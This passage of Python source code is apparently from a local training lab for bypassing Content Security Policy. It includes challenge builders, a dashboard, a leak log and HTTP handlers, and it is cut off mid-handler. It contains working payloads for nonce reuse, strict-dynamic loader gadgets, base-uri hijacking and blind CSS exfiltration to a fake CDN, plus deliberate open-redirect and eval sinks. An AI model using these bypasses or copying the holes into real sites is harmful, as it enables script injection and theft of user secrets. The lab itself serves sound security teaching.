             "document base URL. The nonce in the displayed policy is for <i>this</i> response only — if you paste it "
             "into a payload and reload, the server generates a new random nonce and the injection is blocked.",
    )
    target = (
        target_form("q", q, "Search query", action=P + "/ch/10/")
        + output_box("10", q if q else '<span class="muted">(waiting for input — open Show Inst to get the payload)</span>', "?q=…")
        + f'<script nonce="{nonce}" src="assets/app.js"></script>'
    )
    return ({"Content-Security-Policy": policy}, shell(
        cid="10", title="base-uri missing: hijack a nonce'd relative script", diff="Hard",
        summary="Per-response nonce + strict-dynamic, no base-uri. A relative nonce'd script sits after your injection point.",
        learn="Missing base-uri lets injected <base> redirect relative script URLs; a valid nonce then authorises the hijacked URL.",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts=f'<script src="/static/lab.js?c=10" nonce="{nonce}"></script>',
        link_prefix=P))


def build_11(params, host):
    q = one(params, "q")
    policy = f"script-src 'nonce-{STATIC_NONCE}' 'strict-dynamic'; img-src 'self'; connect-src 'self'"
    payload = f'<script nonce="{STATIC_NONCE}">{prove_js("11")}</script>'
    inst_html = inst(
        why="The policy looks strong: nonce + <code>'strict-dynamic'</code>. But the nonce value is "
            "<b>hardcoded and identical on every response</b> (check with the command below). A nonce only prevents "
            "injection if it is unpredictable and changes on every response — a reused nonce is simply a public "
            "constant that the attacker can put on any injected script tag.",
        steps=[
            "Inspect the CSP header, then reload (or run the curl command below). The nonce never changes.",
            "Since the nonce is known and valid for every response, inject an inline script carrying that nonce "
            "attribute. The browser accepts it just like the app's own nonce'd scripts.",
        ],
        payload=payload,
        try_url=q_link("11", "q", payload),
        note="Quick check: <code>curl -sI http://localhost:8000/ch/11/ | grep -i content-security-policy</code> — run it "
             "twice, the nonce is identical. Causes in real apps: static assets/templates with a baked-in nonce, "
             "cached HTML responses, or a weak/predictable nonce generator. Fix: cryptographically random nonce "
             "(≥128 bits) generated fresh per response, never cached. Also valid: hashes, but only if the whole script "
             "content is fixed.",
    )
    target = echo_target(q, cid="11")
    return ({"Content-Security-Policy": policy}, shell(
        cid="11", title="Hardcoded / reused nonce", diff="Medium",
        summary="The policy has a nonce + strict-dynamic, but the nonce is the same hardcoded value in every response.",
        learn="A nonce reused across responses is a public constant; reuse it on your injected script.",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts=f'<script src="/static/lab.js?c=11" nonce="{STATIC_NONCE}"></script>'))


def build_12(params, host):
    q = one(params, "q")
    widget = one(params, "widget")
    nonce = secrets.token_hex(16)
    policy = f"script-src 'nonce-{nonce}' 'strict-dynamic'; img-src 'self'; connect-src 'self'"
    attack_widget = f"{CDN}/evil.js?c=12"
    inst_html = inst(
        why="There is <b>no host allowlist at all</b> — only a nonce + <code>'strict-dynamic'</code>. That blocks inline "
            "injection and ignores host-source rules, so classic payloads fail. <code>'strict-dynamic'</code> trusts "
            "scripts that are created by an already-trusted script (a nonce'd script). The page includes a trusted "
            "“widget loader” script carrying the valid nonce. That loader reads <code>?widget=&lt;url&gt;</code> and "
            "creates a <code>&lt;script&gt;</code> element pointing at whatever URL you supply. Because the creation "
            "happens inside a nonce'd trusted script, <code>'strict-dynamic'</code> lets the new script load from "
            "<i>any</i> origin — including the CDN.",
        steps=[
            "Confirm that straightforward HTML injection is dead: an inline <code>&lt;script&gt;alert(1)&lt;/script&gt;</code> "
            "in the search box is blocked because it has no valid nonce (and you cannot predict the per-response nonce).",
            "Read the trusted scripts on the page. The widget loader is nonce'd and turns the <code>widget</code> query "
            "parameter into a script tag — a classic trusted-loader gadget.",
            "Point it at attacker JavaScript on the CDN: <code>?widget=http://localhost:8001/evil.js?c=12</code>.",
        ],
        payload=f"?widget={attack_widget}",
        payload_label="Payload: set the widget query parameter",
        try_url=q_link("12", "widget", attack_widget),
        try_label="Run widget payload",
        extra=(
            '<div class="payload-head"><span>What fails (inline HTML injection, no nonce)</span>'
            '<a class="btn" href="' + esc(q_link("12", "q", "<script>alert(1)</script>")) + '">Try inline XSS (blocked ❌)</a>'
            '</div>' + code_block("<script>alert(1)</script>")
        ),
        note="Lesson: under strict-dynamic, stop looking for weak host allowlists. Find a nonce'd/hash'd script that "
             "creates scripts, injects HTML that runs scripts, or evaluates attacker data (DOM XSS gadgets, loaders, "
             "third-party widget bootstraps). The trust flows from the nonce'd script. Also: never let a trusted loader "
             "accept a script URL from a query parameter.",
    )
    target = (
        '<p class="hint">Search reflects <code>q</code> raw into HTML. The trusted widget loader below reads '
        '<code>?widget=&lt;url&gt;</code> and injects it as a script.</p>'
        + target_form("q", q, "Search query")
        + output_box("12", q if q else '<span class="muted">(waiting for input — open Show Inst for the payload)</span>', "?q=…")
        + '<div id="widget-host" class="hint">'
        + ('Trusted widget loader requested: ' + esc(widget) if widget else 'No widget requested.')
        + '</div>'
        + f'<script nonce="{nonce}" src="/ch/12/widget.js"></script>'
    )
    return ({"Content-Security-Policy": policy}, shell(
        cid="12", title="strict-dynamic gadget", diff="Hard",
        summary="Nonce + strict-dynamic only, no host allowlist. A trusted loader turns ?widget= into a <script> element.",
        learn="strict-dynamic trusts scripts created by trusted scripts — find a trusted gadget that creates scripts or runs data.",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts=f'<script src="/static/lab.js?c=12" nonce="{nonce}"></script>'))


def css_round_payload(prefix):
    rules = []
    for d in "0123456789":
        cand = prefix + d
        rules.append(f'#pin[value^="{cand}"]{{background-image:url("{CDN}/leak?d={cand}")}}')
    return "<style>\n" + "\n".join(rules) + "\n</style>"


def build_13(params, host):
    q = one(params, "q")
    policy = f"default-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' {CDN_SP}; connect-src 'self'"
    round1 = css_round_payload("")
    gen_snippet = """prefix => '<style>' + [...'0123456789'].map(d => {
  const p = prefix + d;
  return `#pin[value^="${p}"]{background-image:url("http://localhost:8001/leak?d=${p}")}`;
}).join('') + '</style>'"""
    inst_html = inst(
        why="No JavaScript needed. The app reflects your input raw into HTML and the policy allows inline CSS "
            "(<code>style-src 'unsafe-inline'</code>) plus images from the CDN. CSS attribute selectors can ask yes/no "
            "questions about the DOM and conditionally fetch a URL: <code>#pin[value^=\"4\"]</code> matches only when "
            "the <code>value</code> attribute of the PIN input starts with <code>4</code>. If the rule matches, the "
            "browser requests the <code>background-image</code> URL — a blind oracle that leaks one digit at a time.",
        steps=[
            "Open the leak log in a second tab. Every HTTP request the CDN receives is recorded there.",
            "Submit the round-1 payload: 10 rules guess the first digit (0–9) of <code>#pin</code>'s <code>value</code> "
            "attribute. Only the matching rule fires, so exactly one <code>/leak?d=&lt;digit&gt;</code> request appears.",
            "Read the leaked <code>d</code> value — that is the first digit. Use the generator snippet below with that "
            "prefix to build the next round (rules for <code>40</code>…<code>49</code>), submit it, and see which one hits.",
            "Repeat for each digit. When your prefix reaches all 4 digits and leaks the full PIN, the flag is "
            "revealed on the <a href=\"/leaks\">leak log</a> for your session — read it there and submit the flag to mark the challenge solved.",
        ],
        payload=round1,
        payload_label="Round 1 payload (guesses the first digit 0–9)",
        try_url=q_link("13", "q", round1),
        try_label="Run round 1 payload",
        note="Iterate: leaked <code>d=4</code> → set prefix <code>4</code> → next leak <code>d=48</code> → prefix "
             "<code>48</code> → … until the full 4-digit PIN leaks. This is blind exfiltration: the CSS never reads data "
             "directly, it only turns guesses into conditional network requests. Real targets use the same idea to "
             "steal CSRF tokens, API keys or PII stored in input values/attributes; it works when HTML injection exists, "
             "inline styles are allowed, and <code>img-src</code> permits an attacker-reachable origin. "
             "<code>style-src</code> restrictions and Trusted Types help prevent the injection in the first place.",
        extra=(
            '<div class="payload-head"><span>Open the log / generator for next rounds</span>'
            '<a class="btn" href="/leaks" target="_blank" rel="noopener">Open leak log</a></div>'
            + code_block(gen_snippet)
        ),
    )
    target = (
        '<div class="profile-card">'
        '<div class="avatar">A</div>'
        '<div><strong>Abdelrahim</strong>'
        '<div class="muted">Account PIN (secret, stored in the value attribute — read it with CSS, not your eyes):</div>'
        f'<input id="pin" class="secret-pin" type="text" value="{PIN}" readonly aria-label="secret pin">'
        '</div></div>'
        + target_form("q", q, "Theme CSS / HTML (reflected raw into the page)")
        + output_box("13", '<span class="out-label">Result</span> '
                     + (q if q else '<span class="muted">(waiting for input — open Show Inst for round 1)</span>'), "?q=…")
    )
    return ({"Content-Security-Policy": policy}, shell(
        cid="13", title="Blind CSS exfiltration", diff="Hard",
        summary="No JavaScript needed. Inject CSS attribute-selector rules that leak the secret PIN one digit at a time via CDN requests.",
        learn="If you can inject HTML and inline CSS is allowed, CSS selectors + background-image can exfiltrate DOM attributes blindly.",
        policy_display=header_policy(policy),
        inst_html=inst_html, target_html=target,
        head_scripts='<script src="/static/lab.js?c=13"></script>'))


BUILDERS = {
    "01": build_01, "02": build_02, "03": build_03, "04": build_04,
    "05": build_05, "06": build_06, "07": build_07, "08": build_08,
    "09": build_09, "10": build_10, "11": build_11, "12": build_12,
    "13": build_13,
}


# --------------------------------------------------------------------------- dashboard / leaks

def build_dashboard():
    cards = []
    for ch in CHALLENGES:
        solved = is_solved(ch["id"])
        st_cls = "ch-status solved" if solved else "ch-status"
        st_txt = "SOLVED ✅" if solved else "Open →"
        cards.append(
            f'<a class="ch-card" href="/ch/{ch["id"]}/">'
            f'<div class="top"><span class="num">Challenge {ch["id"]}</span>'
            f'<span class="badge diff-{ch["diff"].lower()}">{ch["diff"]}</span></div>'
            f'<div class="title">{esc(ch["title"])}</div>'
            f'<div class="desc">{esc(ch["summary"])}</div>'
            f'<div class="top"><span class="muted">/ch/{ch["id"]}/</span>'
            f'<span class="{st_cls}" data-badge="{ch["id"]}">{st_txt}</span></div>'
            f'</a>'
        )
    cards_html = "\n".join(cards)

    return f"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>CSP Bypass Lab</title>
<link rel="stylesheet" href="/static/lab.css">
</head>
<body>
<header class="topbar">
  <a class="brand" href="/">🧪 CSP Lab</a>
  <div class="meta">
    <span class="badge">13 challenges</span>
    <a class="btn" href="/leaks">Leak log</a>
    <a class="btn ghost" href="/api/reset">Reset progress</a>
  </div>
</header>
<main class="wrap">
  <section class="hero">
    <h1>CSP Bypass Lab</h1>
    <p>13 hands-on challenges taking you from <code>Report-Only</code> and <code>'unsafe-inline'</code> to
    <code>strict-dynamic</code> gadgets, nonce pitfalls, <code>base-uri</code> hijacking and blind CSS exfiltration.
    Every challenge shows the exact policy it enforces, a vulnerable mini-app, and a <b>Show Inst</b> panel with the full walkthrough.</p>
    <p>The lab imitates a production app on <code>http://localhost:{MAIN_PORT}</code> plus one allowlisted third-party
    CDN on <code>http://localhost:{CDN_PORT}</code>. Everything is local and intentionally vulnerable — do not expose it.</p>
    <div class="tags">
      <span class="badge">Report-Only</span><span class="badge">unsafe-inline / unsafe-eval</span>
      <span class="badge">meta CSP</span><span class="badge">data: URIs</span><span class="badge">JSONP</span>
      <span class="badge">Angular CSTI</span><span class="badge">path allowlist + open redirect</span>
      <span class="badge">nonce reuse</span><span class="badge">strict-dynamic gadgets</span>
      <span class="badge">base-uri</span><span class="badge">CSS exfil</span>
    </div>
  </section>

  <section class="card">
    <h2>How the lab works</h2>
    <ul class="kbd-list">
      <li>Open a challenge, then either type/paste a payload into the target app's form or click the
      <b>Run this payload</b> button inside <b>Show Inst</b>.</li>
      <li>Flags live only on the server — never in page source, never in a cookie. JS exploit payloads must
      prove in-page execution to <code>/api/prove</code> with the session canary the lab UI fetches on page load
      (<code>document.documentElement.dataset.labCanary</code>); only then does the server release the flag to
      your payload. JSONP challenges hand the flag to the callback that runs on the challenge page. In a real
      target you would use <code>alert(document.domain)</code>, cookie theft, etc.</li>
      <li>On success your payload alerts the flag. Paste it into <b>Capture the flag</b> to mark the challenge
      <b>SOLVED ✅</b>. <b>Show Inst</b> stays locked until the flag is submitted. Use
      <a href="/api/reset">Reset progress</a> to start over.</li>
      <li>Challenge 13 is blind CSS exfiltration: leaking the full 4-digit secret PIN to the CDN sets the flag
      cookie. Sneak a look at the <a href="/leaks">leak log</a> while you iterate, then submit the flag.</li>
      <li>Keep DevTools open on the Console tab while testing — blocked loads show the exact CSP directive that refused them.</li>
    </ul>
  </section>

  <section class="card">
    <h2>Read a CSP in 60 seconds</h2>
    {ol([
        "Is it enforced? <code>Content-Security-Policy-Report-Only</code> never blocks. A <code>&lt;meta&gt;</code> policy only covers content parsed after the tag.",
        "Which directive controls scripts? <code>script-src-elem</code> &gt; <code>script-src</code> &gt; <code>default-src</code>.",
        "<code>'unsafe-inline'</code> without a nonce/hash/strict-dynamic? Fire inline XSS and you are done.",
        "<code>'unsafe-eval'</code>? Any eval()/Function()/setTimeout(string) sink becomes JS execution.",
        "Host allowlist? Grep every allowed origin for JSONP, Angular/JS libraries, open redirects and user-upload paths.",
        "<code>data:</code> in script-src? Load <code>&lt;script src=\"data:text/javascript,…\"&gt;</code>.",
        "<code>nonce-…</code>? Check if it is reused/predictable; check if <code>base-uri</code> is missing; check for nonce'd loader gadgets.",
        "<code>'strict-dynamic'</code>? Host allowlist is ignored; you need inline XSS to reuse a nonce, a trusted gadget that creates scripts, or missing <code>base-uri</code>.",
        "No JS execution needed if inline CSS is allowed and sensitive data sits in attributes — try blind CSS exfiltration.",
    ])}
    <div class="note">Multi-word reminder: a directive can look strict and still lose because of <b>ordering</b> (meta),
    <b>bad values</b> (unsafe-inline/eval/data:), <b>trusted hosts</b> (JSONP/libs), <b>trusted scripts</b> (strict-dynamic gadgets)
    or <b>missing directives</b> (base-uri, img/connect exfil channels).</div>
  </section>

  <div class="cols">
    <section class="card">
      <h2>Common traps</h2>
      {ul([
        "<b>Report-Only ≠ enforcing.</b> It only sends reports.",
        "<b>'unsafe-inline' is silently ignored</b> when a nonce, hash or 'strict-dynamic' is present.",
        "<b>Meta CSP ordering:</b> it only applies to content parsed after the tag, and cannot set frame-ancestors, sandbox or report-uri.",
        "<b>Multiple CSP headers/policies intersect:</b> every policy must allow a resource. A weaker second policy does not loosen the first.",
        "<b>'strict-dynamic' ignores host allowlists and 'self'</b> for parser-inserted scripts; trust flows from nonce'd/hash'd scripts.",
        "<b>Allowlisted hosts are still attack surface:</b> JSONP, Angular/JS frameworks, open redirects, user uploads.",
        "<b>Path allowlists + redirects:</b> CSP skips path matching after an HTTP redirect (same origin can still match).",
        "<b>A reused/hardcoded nonce is a public constant</b>, not a secret.",
        "<b>Missing base-uri + relative nonce'd script:</b> inject &lt;base&gt; to hijack where the script loads from.",
        "<b>style-src 'unsafe-inline' + sensitive DOM attributes:</b> blind CSS exfiltration leaks data without any script.",
      ])}
    </section>

    <section class="card">
      <h2>Directive cheat sheet</h2>
      <table>
        <tr><th>Directive</th><th>What you need to know</th></tr>
        <tr><td><code>default-src</code></td><td>Fallback for most directives. If <code>script-src</code> is absent, this controls scripts.</td></tr>
        <tr><td><code>script-src</code></td><td>Allowed script sources. <code>script-src-elem</code> / <code>script-src-attr</code> can override it.</td></tr>
        <tr><td><code>'unsafe-inline'</code></td><td>Allows inline scripts/handlers — ignored if a nonce, hash or 'strict-dynamic' is present.</td></tr>
        <tr><td><code>'unsafe-eval'</code></td><td>Allows eval(), Function(), string timers.</td></tr>
        <tr><td><code>'nonce-…'</code> / <code>'sha256-…'</code></td><td>Whitelists one script. Nonce must be random and fresh per response.</td></tr>
        <tr><td><code>'strict-dynamic'</code></td><td>Trusts scripts created by already-trusted scripts; host allowlists ignored in CSP3 browsers.</td></tr>
        <tr><td><code>base-uri</code></td><td>Restricts &lt;base href&gt;. Missing ⇒ relative URLs hijackable.</td></tr>
        <tr><td><code>style-src</code></td><td>CSS sources; 'unsafe-inline' permits injected &lt;style&gt; (CSS exfil).</td></tr>
        <tr><td><code>img-src</code> / <code>connect-src</code></td><td>Exfiltration channels (beacons, images, fetch).</td></tr>
      </table>
    </section>
  </div>

  <h2>Challenges</h2>
  <div class="grid">
    {cards_html}
  </div>

  <section class="card" style="margin-top:16px">
    <h2>Useful tools</h2>
    {ul([
        '<a href="https://csp-evaluator.withgoogle.com/" target="_blank" rel="noopener">Google CSP Evaluator</a> — paste a policy, it flags unsafe-inline, missing base-uri, weak allowlists and more.',
        '<a href="https://github.com/swisskyrepo/PayloadsAllTheThings" target="_blank" rel="noopener">PayloadsAllTheThings</a> — CSP Bypass section with JSONP endpoints and payload lists.',
        '<a href="https://book.hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html" target="_blank" rel="noopener">HackTricks — CSP bypass</a> — decision tree and techniques.',
        'Browser DevTools Console — every blocked load prints the violated directive and blocked URI.',
    ])}
  </section>

  <p class="footer-note">CSP Bypass Lab · runs locally on ports {MAIN_PORT} (app) and {CDN_PORT} (fake CDN) · <a href="/api/reset">Reset progress</a></p>
</main>
<script src="/static/lab.js"></script>
</body>
</html>"""


def build_leaks_page(sid=""):
    with LOCK:
        entries = list(reversed(LEAKS))
    rows = []
    for e in entries:
        d = e.get("d")
        verdict = '<span class="ch-status solved">FULL PIN LEAKED ✅</span>' if d == PIN else '<span class="muted">prefix guess</span>'
        rows.append(
            "<tr><td class=\"nowrap\">" + esc(time.strftime("%H:%M:%S", time.localtime(e["time"])))
            + "</td><td>" + esc(e.get("query", "")) + "</td><td>" + verdict + "</td></tr>"
        )
    if not rows:
        rows_html = '<tr><td colspan="3" class="muted">No leaks yet. Run the round 1 CSS payload on Challenge 13, then come back (this page refreshes automatically).</td></tr>'
    else:
        rows_html = "\n".join(rows)
    flag_note = ""
    if sid and (sid, "13") in PROVEN and any(e.get("d") == PIN for e in entries):
        flag_note = ('<div class="note">🏁 Full PIN leaked! Challenge 13 flag: <code>' + esc(FLAGS["13"]) +
                     '</code> — paste it into the <b>Capture the flag</b> card on Challenge 13 to mark it solved.</div>')
    return f"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta http-equiv="refresh" content="2">
<title>CSP Lab · Leak log</title>
<link rel="stylesheet" href="/static/lab.css">
</head>
<body>
<header class="topbar">
  <a class="brand" href="/">🧪 CSP Lab</a>
  <div class="meta"><span class="badge">CDN request log</span><a class="btn" href="/ch/13/">Back to Challenge 13</a></div>
</header>
<main class="wrap">
  <section class="card">
    <h1>Leak log (CDN origin)</h1>
    <p class="lede">Every request that reaches <code>http://localhost:{CDN_PORT}/leak</code> is listed here. This page refreshes every 2 seconds.</p>
    <div class="note">On Challenge 13, each round's CSS matches only the correct prefix and triggers one background-image request.
    Read the leaked <code>d=…</code> value, use it as the prefix for the next round, and repeat until the full 4-digit PIN leaks.</div>
    {flag_note}
    <table class="leaks-table" style="margin-top:14px">
      <tr><th>Time</th><th>Request query</th><th>Result</th></tr>
      {rows_html}
    </table>
  </section>
</main>
</body>
</html>"""


# --------------------------------------------------------------------------- JS served by the app

CH04_APP_JS = r"""window.addEventListener('DOMContentLoaded', function () {
  var out = document.getElementById('calc-out');
  if (!out) return;
  var code = new URLSearchParams(location.search).get('code');
  if (!code) return;
  try {
    var r = eval(code);
    out.textContent = (r === undefined) ? 'undefined' : String(r);
  } catch (err) {
    out.textContent = '\u26a0\ufe0f ' + err.message;
  }
});
"""

CH10_BENIGN_APP_JS = "console.log('ch10: legitimate relative footer script loaded from same origin');\n"

CH12_WIDGET_JS = r"""(function () {
  var host = document.getElementById('widget-host');
  var src = null;
  try { src = new URLSearchParams(location.search).get('widget'); } catch (e) {}
  if (!src) return;
  if (host) host.textContent = 'Trusted widget loader requested: ' + src;
  var s = document.createElement('script');
  s.src = src;
  document.body.appendChild(s);
})();
"""


def evil_js(cid):
    cid = re.sub(r"\D", "", str(cid))[:2] or "00"
    return (
        "(async function () {\n"
        "  var id = " + json.dumps(cid) + ";\n"
        "  var t = '';\n"
        "  for (var i = 0; i < 50; i++) {\n"
        "    t = document.documentElement.dataset.labCanary || '';\n"
        "    if (t) break;\n"
        "    await new Promise(function (r) { setTimeout(r, 100); });\n"
        "  }\n"
        "  try {\n"
        "    var r = await fetch(location.origin + '/api/prove', {\n"
        "      method: 'POST',\n"
        "      headers: { 'Content-Type': 'application/json' },\n"
        "      body: JSON.stringify({ c: id, t: t })\n"
        "    });\n"
        "    var d = await r.json();\n"
        "    if (d && d.flag) alert('CSP BYPASSED \u2705 \u2014 flag: ' + d.flag);\n"
        "    else alert('CSP BYPASSED \u2705 \u2014 external script executed, but proof failed');\n"
        "  } catch (e) {\n"
        "    alert('CSP BYPASSED \u2705 \u2014 external script executed (id ' + id + ')');\n"
        "  }\n"
        "})();\n"
    )


def jsonp_js_response(cb, payload, flag=None, cid=None):
    # No cookie is ever set: the flag reaches the player only as the JSONP callback
    # argument when the payload script executes on the challenge page.
    return cb + "(" + json.dumps(payload) + ");\n"


# --------------------------------------------------------------------------- HTTP handlers

class BaseLabHandler(BaseHTTPRequestHandler):
    server_version = "CSPLab/1.0"
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def _send(self, code, body=b"", headers=None, content_type="text/html; charset=utf-8"):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        for k, v in (headers or {}).items():
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if self.command != "HEAD" and body:
            try:
                self.wfile.write(body)
            except (BrokenPipeError, ConnectionResetError):
                pass

    def _redirect(self, location):
        self.send_response(302)
        self.send_header("Location", location)
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", "0")
        self.end_headers()

    def _no_content(self):
        self.send_response(204)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def _not_found(self):
        self._send(404, "<!doctype html><meta charset=utf-8><title>404</title>"
                        "<body style='font-family:sans-serif;padding:2rem'>"
                        "<h1>404</h1><p>Nothing here. <a href='/'>Back to CSP Lab</a></p></body>")

    def do_HEAD(self):
        self.do_GET()

    def do_GET(self):
        parts = urllib.parse.urlsplit(self.path)
        path = parts.path
        params = urllib.parse.parse_qs(parts.query, keep_blank_values=True)
        host = self.headers.get("Host", f"localhost:{MAIN_PORT}")
        try:
            self.route_main(path, parts.query, params, host)
        except (BrokenPipeError, ConnectionResetError):
            pass

    def do_POST(self):
        parts = urllib.parse.urlsplit(self.path)
        path = parts.path
        params = urllib.parse.parse_qs(parts.query, keep_blank_values=True)
        try:
            self.route_post(path, params)
        except (BrokenPipeError, ConnectionResetError):
            pass

    def referer_path(self):
        ref = self.headers.get("Referer", "")
        if not ref:
            return ""
        try:
            return urllib.parse.urlsplit(ref).path
        except ValueError:
            return ""

    def read_json_body(self):
        try:
            length = int(self.headers.get("Content-Length", "0") or "0")
        except ValueError:
            length = 0
        if length <= 0 or length > 8192:
            return None
        raw = self.rfile.read(length)
        try:
            data = json.loads(raw.decode("utf-8"))
        except (ValueError, UnicodeDecodeError):
            return None
        return data if isinstance(data, dict) else None

    def request_sid(self):
        return sid_from_cookie(self.headers.get("Cookie", ""))

    def handle_prove(self):
        content_type = (self.headers.get("Content-Type", "") or "").split(";", 1)[0].strip().lower()
        body = self.read_json_body()
        cid = str(body.get("c", "")) if body else ""
        sid = self.request_sid()
        token = str(body.get("t", "")) if body else ""
        with LOCK:
            expected = CANARIES.get((sid, cid), "")
        valid = (
            content_type == "application/json"
            and cid in PROVE_CIDS
            and sid
            and token
            and token == expected
            and self.referer_path() == f"/ch/{cid}/"
        )
        if not valid:
            self._send(403, json.dumps({"error": "prove requires a POST with this session's canary from the matching challenge page"}),
                       content_type="application/json; charset=utf-8")
            return
        with LOCK:
            PROVEN.add((sid, cid))
        self._send(200, json.dumps({"flag": FLAGS[cid]}),
                   content_type="application/json; charset=utf-8")

    def handle_canary(self, params):
        cid = one(params, "c")
        sid = self.request_sid()
        if not sid or cid not in FLAGS or self.referer_path() != f"/ch/{cid}/":
            self._send(403, json.dumps({"error": "canary requires the matching challenge page"}),
                       content_type="application/json; charset=utf-8")
            return
        self._send(200, json.dumps({"t": canary_for(sid, cid)}),
                   content_type="application/json; charset=utf-8")

    def route_post(self, path, params):
        if path == "/api/prove":
            self.handle_prove()
        else:
            self._send(405, "Method Not Allowed", headers={"Allow": "GET, HEAD"})

    def route_main(self, path, raw_query, params, host):
        # dashboard + lab assets
        if path in ("/", "/index.html"):
            self._send(200, build_dashboard())
            return
        if path in ("/static/lab.css",):
            self._send_file(os.path.join(ROOT, "static", "lab.css"), "text/css; charset=utf-8")
            return
        if path in ("/static/lab.js", "/trusted/lab.js"):
            self._send_file(os.path.join(ROOT, "static", "lab.js"), "application/javascript; charset=utf-8")
            return
        if path == "/favicon.ico":
            self._no_content()
            return

        # API
        if path == "/api/status":
            self._send(200, json.dumps(status_json()), content_type="application/json; charset=utf-8")
            return
        if path == "/api/check":
            cid = one(params, "c")
            flag = one(params, "flag").strip()
            correct = cid in FLAGS and flag == FLAGS[cid]
            if correct:
                mark_solved(cid)
            self._send(200, json.dumps({"correct": correct}), content_type="application/json; charset=utf-8")
            return
        if path == "/api/canary":
            self.handle_canary(params)
            return
        if path == "/api/leak":
            d = one(params, "d")
            with LOCK:
                LEAKS.append({"time": time.time(), "query": raw_query, "d": d})
            if d == PIN:
                sid = self.request_sid()
                if sid:
                    with LOCK:
                        PROVEN.add((sid, "13"))
            self._send(200, GIF, content_type="image/gif")
            return
        if path == "/api/reset":
            reset_state()
            self._redirect("/")
            return
        if path == "/api/jsonp":
            cb = one(params, "callback")
            if not JSONP_CALLBACK_RE.match(cb):
                self._send(400, "/* callback must be a simple JS identifier */",
                           content_type="application/javascript; charset=utf-8")
                return
            ref = self.referer_path()
            if ref == "/ch/08/":
                jsonp_cid = "08"
            elif ref == "/ch/09/":
                jsonp_cid = "09"
            else:
                jsonp_cid = None
            if jsonp_cid and self.request_sid():
                flag = FLAGS[jsonp_cid]
                body = jsonp_js_response(cb, flag, flag=flag, cid=jsonp_cid)
            else:
                payload = {"endpoint": "/api/jsonp", "ok": True,
                           "hint": "same-origin JSONP callback executed in the page origin"}
                body = jsonp_js_response(cb, payload)
            self._send(200, body, content_type="application/javascript; charset=utf-8")
            return
        if path == "/leaks":
            self._send(200, build_leaks_page(self.request_sid()))
            return

        # deliberately vulnerable open redirect used by Challenge 08
        if path == "/trusted/go":
            to = one(params, "to")
            if to:
                self._redirect(to)
            else:
                self._send(400, "missing ?to= target")
            return

        # challenge-specific JS assets
        if path == "/ch/04/app.js":
            self._send(200, CH04_APP_JS, content_type="application/javascript; charset=utf-8")
            return
        if path == "/ch/10/assets/app.js":
            self._send(200, CH10_BENIGN_APP_JS, content_type="application/javascript; charset=utf-8")
            return
        if path == "/ch/12/widget.js":
            self._send(200, CH12_WIDGET_JS, content_type="application/javascript; charset=utf-8")
            return

        # challenge pages
        m = re.fullmatch(r"/ch/(\d\d)", path)
        if m and m.group(1) in BUILDERS:
            loc = f"/ch/{m.group(1)}/" + (("?" + raw_query) if raw_query else "")
            self._redirect(loc)
            return
        m = re.fullmatch(r"/ch/(\d\d)/", path)
        if m and m.group(1) in BUILDERS:
            cid = m.group(1)
            headers, body = BUILDERS[cid](params, host)
            out_headers = dict(headers)
            out_headers["Referrer-Policy"] = "unsafe-url"
            if not self.request_sid():
                # Session-only id (never the flag): binds canary/proof to this browser.
                out_headers["Set-Cookie"] = f"lab_sid={secrets.token_hex(16)}; Path=/; HttpOnly; SameSite=Lax"
            self._send(200, body, headers=out_headers)
            return

        self._not_found()

    def _send_file(self, file_path, content_type):
        try:
            with open(file_path, "rb") as fh:
                data = fh.read()
        except OSError:
            self._send(404, "not found", content_type="text/plain; charset=utf-8")
            return
        self._send(200, data, content_type=content_type)


class CdnHandler(BaseLabHandler):
    server_version = "CSPLabCDN/1.0"

    def route_post(self, path, params):
        self._send(405, "Method Not Allowed", headers={"Allow": "GET, HEAD"})

    def route_main(self, path, raw_query, params, host):
        if path == "/favicon.ico":
            self._no_content()
            return
        if path == "/":
            body = (
                "<!doctype html><meta charset=utf-8><title>Fake CDN</title>"
                "<body style='font-family:system-ui,sans-serif;background:#0b1020;color:#e6ecff;padding:2rem'>"
                "<h1>Fake CDN origin (localhost:8001)</h1>"
                "<p>This origin is allowlisted by some challenges.</p><ul>"
                "<li><code>/jsonp?callback=NAME</code> — JSONP endpoint</li>"
                "<li><code>/angular.min.js</code> — AngularJS 1.6.9</li>"
                "<li><code>/evil.js?c=12</code> — attacker JavaScript helper used by gadgets</li>"
                "<li><code>/assets/app.js</code> — attacker <code>assets/app.js</code> used by base-uri hijack</li>"
                "<li><code>/leak?d=...</code> — logs requests for Challenge 13 (see app /leaks)</li>"
                "</ul></body>"
            )
            self._send(200, body)
            return
        if path == "/jsonp":
            cb = one(params, "callback")
            if not JSONP_CALLBACK_RE.match(cb):
                self._send(400, "/* callback must be a simple JS identifier */",
                           content_type="application/javascript; charset=utf-8")
                return
            if self.referer_path() == "/ch/06/" and self.request_sid():
                flag = FLAGS["06"]
                body = jsonp_js_response(cb, flag, flag=flag, cid="06")
            else:
                payload = {"provider": "fake-cdn", "ok": True,
                           "hint": "JSONP endpoint on an allowlisted origin — callback executed!"}
                body = jsonp_js_response(cb, payload)
            self._send(200, body, content_type="application/javascript; charset=utf-8")
            return
        if path == "/angular.min.js":
            self._send_file(os.path.join(ROOT, "angular.min.js"), "application/javascript; charset=utf-8")
            return
        if path == "/evil.js":
            cid = one(params, "c", "12")
            self._send(200, evil_js(cid), content_type="application/javascript; charset=utf-8")
            return
        if path == "/assets/app.js":
            self._send(200, evil_js("10"), content_type="application/javascript; charset=utf-8")
            return
        if path == "/leak":
            # Cross-origin CSS background-image request lands here. Redirect it to the app
            # origin's /api/leak so the state/log and proven-session flag reveal live with the app.
